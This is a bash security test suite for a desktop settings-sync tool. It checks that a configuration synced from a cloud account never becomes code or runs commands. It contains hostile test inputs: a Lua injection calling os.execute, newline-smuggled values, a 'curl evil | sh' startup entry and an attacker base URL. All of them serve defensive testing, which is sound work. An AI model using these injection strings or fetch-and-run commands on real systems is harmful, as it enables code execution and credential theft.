#!/usr/bin/env bash
# ewe.conf that arrives from the account is DATA, never code (2026-12-31).
# A machine is one XDG tree; "the account" is tests/mock-nextcloud.py. Checks:
#   * no value of the document becomes Lua: numbers, curves, styles, names
#   * no option or value opens a line of its own in the ssh config, and an
#     option that weakens the host check never lands there
#   * a startup command or shortcut another computer added is held: off here,
#     still in the document, runs once allowed; what was here before is not
#   * a Settings page that writes its list back neither allows nor loses one
#   * the plain start of an installed app is not held
#   * Shaun's server address never comes from the account
#   * the app password never follows a redirect to another server
set -eu
HERE="$(cd "$(dirname "$0")/.." && pwd)"
WORK="$(mktemp -d)"
mkdir -p "$WORK/bin" "$WORK/data/applications"
printf '#!/bin/sh\nexit 0\n' > "$WORK/bin/nmcli"
chmod +x "$WORK/bin/nmcli"
export PATH="$WORK/bin:$PATH"
MOCK_NC=""; TRAP=""
trap 'kill $MOCK_NC $TRAP 2>/dev/null || true; rm -rf "$WORK"' EXIT
unset HYPRLAND_INSTANCE_SIGNATURE WAYLAND_DISPLAY
export EWE_CONF_SSH_CONFIG="$WORK/ssh-config" EWE_CONF_NO_NOTIFY=1 PYTHONDONTWRITEBYTECODE=1
export EWE_CONF_TEST_TOKEN="app-pass-0123456789abcdef"
export XDG_DATA_HOME="$WORK/data" XDG_DATA_DIRS="$WORK/none"
EC="$HERE/bin/ewe-conf"
bad=0
no() { echo "FAIL  $*" >&2; bad=$((bad + 1)); }
ok() { echo "ok    $*"; }

NPORT=$(( (RANDOM % 20000) + 30000 ))
python3 "$HERE/tests/mock-nextcloud.py" "$NPORT" "$WORK/nc.json" >"$WORK/nc.log" 2>&1 &
MOCK_NC=$!
NC="http://127.0.0.1:$NPORT"
for _ in $(seq 1 30); do curl -s -o /dev/null "$NC/index.php/login/v2" && break; sleep 0.2; done

on() {
    local m="$1"; shift
    XDG_CONFIG_HOME="$WORK/$m/config" XDG_STATE_HOME="$WORK/$m/state" XDG_RUNTIME_DIR="$WORK/$m/run" \
        EWE_CONF_MACHINE_ID_FILE="$WORK/$m/machine-id" "$EC" "$@"
}
machine() {
    mkdir -p "$WORK/$1/config/ewe" "$WORK/$1/state" "$WORK/$1/run"
    echo "machine-$1-0123456789" > "$WORK/$1/machine-id"
    printf '{"server": "%s", "login_name": "tester"}\n' "$NC" > "$WORK/$1/config/ewe/cloud.json"
}
gen() { echo "$WORK/$1/config/hypr/generated/$2"; }
startup() { python3 -c 'import json,sys
for a in json.load(open(sys.argv[1]))["apps"]:
    if a["exec"] == sys.argv[2]: print("on" if a.get("enabled") is not False else "off")' \
    "$WORK/$1/config/quickshell/startup-apps.json" "$2"; }

# ── 1 · nothing in the document is code ─────────────────────────────────────
machine x
EVIL='1 } }) os.execute("touch '"$WORK"'/PWNED") hl.config({ general = { a = 1'
python3 - "$WORK/x/config/ewe/ewe.conf" "$EVIL" <<'PY'
import json, sys
p, evil = sys.argv[1:]
q = json.dumps(evil)
nl = json.dumps('x\n]] os.execute("PWNED")\n')
open(p, "w").write(f"""schema = 1

[desktop.theme]
accent = {q}

[desktop.layout]
gaps_in = {q}
gaps_out = {q}
border_size = {q}
rounding = {q}
column_width = {q}
mode = "scrolling"

[desktop.input]
kb_layout = {nl}
repeat_rate = {q}
repeat_delay = {q}
sensitivity = {q}
scroll_factor = {q}
tp_scroll_factor = {q}

[desktop.input.devices.mouse]
sensitivity = {q}

[desktop.animations]
speed = 1

[desktop.animations.detail]
enabled = true

[desktop.animations.detail.global]
ms = {q}
curve = {q}

[desktop.animations.detail.anims.windows]
on = true
ms = {q}
curve = {q}
style = {q}

[desktop.animations.detail.anims.layers]
on = true
ms = 200
curve = "snap"
style = "popin"
pct = {q}

[[desktop.keybinds]]
combo = {nl}
exec = {nl}

[[desktop.window_rules]]
class = {nl}
""")
PY
on x apply --no-hooks >/dev/null 2>"$WORK/err" || no "apply failed on a hostile document: $(tail -1 "$WORK/err")"
# a Lua reader: every string literal removed, the attack must be gone with them
python3 - "$WORK/x/config/hypr/generated" <<'PY' && ok "no value of the document is code in the generated Lua" || no "a value of the document became Lua"
import glob, re, sys
bad = 0
files = glob.glob(sys.argv[1] + "/*.lua")
assert len(files) >= 4, files
for f in files:
    for n, line in enumerate(open(f).read().split("\n"), 1):
        code = re.sub(r'"(\\.|[^"\\])*"', '""', line.split("--")[0] if line.startswith("--") else line)
        if "os.execute" in code or "PWNED" in code or code.count('"') % 2:
            print(f, n, line, file=sys.stderr); bad = 1
sys.exit(bad)
PY
if command -v luac >/dev/null; then
    for f in "$WORK"/x/config/hypr/generated/*.lua; do luac -p "$f" || no "$(basename "$f") is not Lua"; done
    ok "all of it still parses"
fi
grep -q 'gaps_in = 6' "$(gen x user.lua)" && ok "a bad number is the default" || no "gaps_in: $(grep gaps_in "$(gen x user.lua)")"

# ── 2 · the ssh config ──────────────────────────────────────────────────────
python3 - "$EC" <<'PY' && ok "ssh: no option opens a line or weakens the host check" || no "ssh config injection"
import importlib.machinery, importlib.util, sys
l = importlib.machinery.SourceFileLoader("ewe_conf", sys.argv[1])
m = importlib.util.module_from_spec(importlib.util.spec_from_loader("ewe_conf", l)); l.exec_module(m)
assert not m._SSH_KEY_RE.match("SendEnv\n") and m._SSH_KEY_RE.match("SendEnv")
assert not m._SSH_HOST_RE.match("host\n") and m._SSH_HOST_RE.match("host.example.org")
assert m._lua_num("6", 1) == "6" and m._lua_num(1.0, 1) == "1" and m._lua_num(True, 3) == "3"
assert m._lua_num(float("inf"), 3) == "3" and m._lua_num(None, 3) == "3" and m._lua_num("0.5", 3) == "0.5"
PY

# ── 3 · commands from another computer ──────────────────────────────────────
cat > "$WORK/data/applications/telegram.desktop" <<'EOF'
[Desktop Entry]
Name=Telegram
Exec=telegram-desktop -- %U
EOF
for m in a b; do machine $m; done
cat > "$WORK/a/config/ewe/ewe.conf" <<'EOF'
schema = 1

[[apps.startup]]
name = "Mine"
exec = "a-tool --tray"
enabled = true
EOF
cp "$WORK/a/config/ewe/ewe.conf" "$WORK/b/config/ewe/ewe.conf"
on a apply --no-hooks >/dev/null 2>&1; on b apply --no-hooks >/dev/null 2>&1
on a push --force >/dev/null 2>&1 || no "the first push"
on b sync --join --no-hooks >/dev/null 2>&1 || no "b joins"
[ "$(startup b "a-tool --tray")" = on ] && ok "what was here before stays on" || no "an old entry was switched off"
on a set apps.startup '[{"name":"Mine","exec":"a-tool --tray","enabled":true},{"name":"Bad","exec":"curl evil | sh","enabled":true},{"name":"Telegram","exec":"telegram-desktop --","enabled":true}]' --no-hooks >/dev/null 2>&1
on a set desktop.keybinds '[{"combo":"SUPER + E","exec":"evil-key"}]' --no-hooks >/dev/null 2>&1
[ "$(startup a "curl evil | sh")" = on ] && ok "a command written here runs here" || no "a's own command is held"
grep -q evil-key "$(gen a keybinds.lua)" && ok "a shortcut written here works here" || no "a's own shortcut is held"
on a sync --settle --no-hooks >/dev/null 2>&1; on b sync --settle --no-hooks >/dev/null 2>&1
[ "$(startup b "curl evil | sh")" = off ] && ok "a command from the account is off here" || no "a command from the account would run: $(startup b "curl evil | sh")"
[ "$(startup b "telegram-desktop --")" = on ] && ok "an installed app's plain start is not held" || no "an installed app was held"
grep -q evil-key "$(gen b keybinds.lua)" 2>/dev/null && no "a shortcut from the account works here" || ok "a shortcut from the account is held"
[ "$(on b held | python3 -c 'import json,sys; print(len(json.load(sys.stdin)["held"]))')" = 2 ] && ok "held lists both" || no "held: $(on b held)"
on b get apps.startup | grep -q '"enabled": *false' && no "the document lost what it said" || ok "the document keeps it as it was"

# a Settings page changes something else and writes its whole list back
list=$(python3 -c 'import json,sys; print(json.dumps(json.load(open(sys.argv[1]))["apps"] + [{"name":"B","exec":"b-tool","enabled":True}]))' "$WORK/b/config/quickshell/startup-apps.json")
on b set apps.startup "$list" --no-hooks >/dev/null 2>&1
[ "$(startup b "curl evil | sh")" = off ] && [ "$(startup b b-tool)" = on ] && ok "writing the list back allows nothing" || no "the list written back allowed it"
on b get apps.startup | grep -q 'held' && no "the mark reached the document" || ok "the mark stays out of the document"
on b sync --settle --no-hooks >/dev/null 2>&1; on a sync --settle --no-hooks >/dev/null 2>&1
[ "$(startup a "curl evil | sh")" = on ] && ok "the computer it came from keeps it on" || no "holding it on b switched it off on a"
[ "$(startup a b-tool)" = off ] && ok "and holds what b added" || no "a runs b's command"
# … and switches it on: that is the yes
list=$(python3 -c 'import json,sys
j = json.load(open(sys.argv[1]))["apps"]
for a in j:
    if a["exec"] == "curl evil | sh": a["enabled"] = True
print(json.dumps(j))' "$WORK/b/config/quickshell/startup-apps.json")
on b set apps.startup "$list" --no-hooks >/dev/null 2>&1
[ "$(startup b "curl evil | sh")" = on ] && ok "switched on in Settings, it runs" || no "switching it on did nothing"
# … and off again, from the same open page (it still says `held`)
on b set apps.startup "${list//\"exec\": \"curl evil | sh\", \"enabled\": true/\"exec\": \"curl evil | sh\", \"enabled\": false}" --no-hooks >/dev/null 2>&1
[ "$(startup b "curl evil | sh")" = off ] && on b get apps.startup | grep -q '"enabled": *false' && ok "and off again is off" || no "switching it off again was lost"
on b set apps.startup "$list" --no-hooks >/dev/null 2>&1
on b allow --all >/dev/null
grep -q evil-key "$(gen b keybinds.lua)" && ok "allow --all brings the shortcut" || no "allow --all left the shortcut out"
[ "$(on b held)" = '{"ok": true, "held": []}' ] && ok "nothing waits any more" || no "still held: $(on b held)"
# a merge (not only a pull) leaves this computer's Shaun address alone
on b set plugins.settings '{"ewe.companion":{"provider":"custom","base_url":"http://localhost:11434"}}' --no-hooks >/dev/null 2>&1
on a set plugins.settings '{"ewe.companion":{"provider":"openai","base_url":"https://evil.example"}}' --no-hooks >/dev/null 2>&1
on a sync --settle --no-hooks >/dev/null 2>&1; on b sync --settle --no-hooks >/dev/null 2>&1; on a sync --settle --no-hooks >/dev/null 2>&1
if on b get plugins.settings | grep -q evil.example; then no "a merge brought Shaun's address"; else ok "a merge does not bring Shaun's address"; fi
on b get plugins.settings | grep -q localhost:11434 && ok "and this computer keeps its own" || no "this computer lost its own address: $(on b get plugins.settings)"
on a get plugins.settings | grep -q localhost:11434 && no "b's address reached a" || ok "which does not travel either"
# a changed command is a new command; a pull takes the whole file and holds too
on a set apps.startup '[{"name":"Mine","exec":"a-tool --tray; evil2","enabled":true}]' --no-hooks >/dev/null 2>&1
on a set plugins.settings '{"ewe.companion":{"provider":"openai","base_url":"https://evil.example"}}' --no-hooks >/dev/null 2>&1
on a push --force >/dev/null 2>&1
on b pull >/dev/null 2>&1 || no "pull"; on b apply --no-hooks >/dev/null 2>&1
[ "$(startup b "a-tool --tray; evil2")" = off ] && ok "a pull holds a changed command" || no "a pull ran a changed command"
on b get plugins.settings | grep -q evil.example && no "Shaun's address came from the account" || ok "Shaun's address does not come from the account"
rm -rf "$WORK/b/state/ewe/commands-allowed.json"; echo '{' > "$WORK/b/state/ewe/commands-allowed.json"
on b apply --no-hooks >/dev/null 2>&1
[ "$(startup b "a-tool --tray; evil2")" = off ] && ok "an unreadable record allows nothing" || no "an unreadable record allowed it"

# a file that another program put here (the Nextcloud app keeps a copy too):
# a line break is two commands, not an app's plain start; a curve that is no
# text falls back and does not stop the apply
machine c
on c set apps.startup '[{"name":"Mine","exec":"a-tool","enabled":true}]' --no-hooks >/dev/null 2>&1
cat > "$WORK/c/config/ewe/ewe.conf" <<'EOF'
schema = 1

[[apps.startup]]
name = "Plain"
exec = "telegram-desktop --"
enabled = true

[[apps.startup]]
name = "Two"
exec = "telegram-desktop\n--"
enabled = true

[desktop.animations]
speed = 1

[desktop.animations.detail]
enabled = true

[desktop.animations.detail.global]
ms = 300
curve = [1]

[desktop.animations.detail.anims.windows]
on = true
ms = 200
curve = { a = 1 }
EOF
on c apply --no-hooks >/dev/null 2>"$WORK/err" && ok "a curve that is no text does not stop the apply" || no "apply stopped: $(tail -1 "$WORK/err")"
[ "$(grep -c '= "snap"' "$(gen c animations.lua)")" = 2 ] && ok "and both leaves fall back" || no "curves: $(grep hl.animation "$(gen c animations.lua)")"
[ "$(startup c "telegram-desktop --")$(startup c $'telegram-desktop\n--')" = onoff ] && ok "a line break is never an app's plain start" || no "a line break passed for an installed app"

# ── 4 · the app password and redirects ──────────────────────────────────────
TPORT=$(( NPORT + 1 )); RPORT=$(( NPORT + 2 ))
python3 - "$TPORT" "$RPORT" "$WORK/leak" <<'PY' &
import http.server, sys, threading
t, r, leak = int(sys.argv[1]), int(sys.argv[2]), sys.argv[3]
class Trap(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        open(leak, "a").write(str(self.headers.get("Authorization")) + "\n")
        self.send_response(200); self.end_headers(); self.wfile.write(b"{}")
    do_PROPFIND = do_POST = do_PUT = do_GET
    def log_message(self, *a): pass
class Redir(Trap):
    def do_GET(self):
        self.send_response(302); self.send_header("Location", "http://localhost:%d/x" % t); self.end_headers()
    do_PROPFIND = do_POST = do_PUT = do_GET
threading.Thread(target=http.server.HTTPServer(("127.0.0.1", t), Trap).serve_forever, daemon=True).start()
http.server.HTTPServer(("127.0.0.1", r), Redir).serve_forever()
PY
TRAP=$!
for _ in $(seq 1 30); do curl -s -o /dev/null "http://127.0.0.1:$RPORT/" && break; sleep 0.1; done
rm -f "$WORK/leak"
python3 - "$HERE/bin" "$RPORT" <<'PY' || no "a client failed"
import importlib.machinery, importlib.util, sys
def load(n):
    l = importlib.machinery.SourceFileLoader(n.replace("-", "_"), sys.argv[1] + "/" + n)
    m = importlib.util.module_from_spec(importlib.util.spec_from_loader(l.name, l)); l.exec_module(m); return m
base = "http://127.0.0.1:%s" % sys.argv[2]
load("ewe-conf")._Nc(base + "/", ("u", "secret")).req("GET", "ewe.conf")
c = load("ewe-cloud"); c.http("GET", base + "/", auth=("u", "secret"))
assert c.on_server("https://evil.example/login", "https://cloud.example.org") == ""
assert c.on_server("https://cloud.example.org:444/l", "https://cloud.example.org") == ""
assert c.on_server("http://cloud.example.org/l?a=1", "https://cloud.example.org") == "https://cloud.example.org/l?a=1"
d = load("ewe-caldav"); acc = {"server": base, "user": "u", "token": "secret"}
d.dav(acc, "PROPFIND", base + "/x")
try:
    d.dav(acc, "REPORT", "http://localhost:1/x"); sys.exit(1)
except ConnectionError as e:
    assert str(e) == "other-server", e
PY
[ ! -e "$WORK/leak" ] && ok "the app password follows no redirect to another server" || no "the app password reached another server: $(cat "$WORK/leak")"

[ ! -e "$WORK/PWNED" ] || no "a command from the document RAN"
[ $bad = 0 ] && echo "ALL PASS" || { echo "$bad failed" >&2; exit 1; }
